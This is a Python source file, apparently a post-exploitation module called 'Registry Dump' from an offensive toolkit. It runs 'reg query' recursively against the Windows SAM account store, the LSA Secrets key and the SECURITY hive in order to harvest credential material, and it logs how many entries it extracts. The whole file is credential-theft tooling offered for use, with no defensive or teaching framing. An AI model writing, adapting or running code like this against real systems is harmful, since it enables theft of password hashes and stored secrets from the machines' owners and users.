import subprocess
from typing import Optional, Dict, Any
import sys
sys.path.insert(0, '/'.join(__file__.split('/')[:-4]))

try:
    from console_logger import ConsoleLogger, LogLevel
except ImportError:
    ConsoleLogger = None

class RegistryDump:
    def __init__(self, logger=None):
        self.name = "Registry Dump"
        self.description = "Extract sensitive data from Windows registry (SAM, LSA)"
        self.target_os = "Windows"
        self.logger = logger or (ConsoleLogger() if ConsoleLogger else None)
        
    def extract(self, hive: str = "SAM") -> Dict[str, Any]:
        results = {
            "module": self.name,
            "hive": hive,
            "status": "pending",
            "details": {}
        }
        
        try:
            if self.logger:
                self.logger.log(f"Dumping {hive} registry hive", LogLevel.WARNING, indent=1)
            
            registry_data = self._dump_registry_hive(hive)
            
            if registry_data:
                results["status"] = "successful"
                results["details"]["data_extracted"] = True
                results["details"]["entry_count"] = len(registry_data)
                results["details"]["data"] = registry_data
                
                if self.logger:
                    self.logger.log(f"Extracted {len(registry_data)} registry entries from {hive}", LogLevel.SUCCESS, indent=2)
            else:
                results["status"] = "failed"
                results["details"]["reason"] = f"Unable to dump {hive} hive"
                if self.logger:
                    self.logger.log(f"Unable to dump {hive} hive", LogLevel.ERROR, indent=2)
            
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
            if self.logger:
                self.logger.log(f"Error: {e}", LogLevel.ERROR, indent=2)
        
        return results
    
    def _dump_registry_hive(self, hive: str) -> Optional[list]:
        try:
            hive_paths = {
                "SAM": "HKLM\\SAM\\SAM\\Domains\\Account\\Users",
                "LSA": "HKLM\\SECURITY\\Policy\\Secrets",
                "SECURITY": "HKLM\\SECURITY\\SAM"
            }
            
            reg_path = hive_paths.get(hive, hive)
            
            result = subprocess.run(
                ["reg", "query", reg_path, "/s"],
                capture_output=True,
                timeout=10
            )
            
            if result.returncode == 0:
                output = result.stdout.decode()
                entries = self._parse_registry_output(output)
                return entries
            
            return None
        except:
            return None
    
    def _parse_registry_output(self, output: str) -> list:
        entries = []
        for line in output.split('\n'):
            if line.strip() and not line.startswith(' '):
                entries.append({
                    "key": line.strip(),
                    "encrypted": True
                })
        return entries

post_module = RegistryDump()
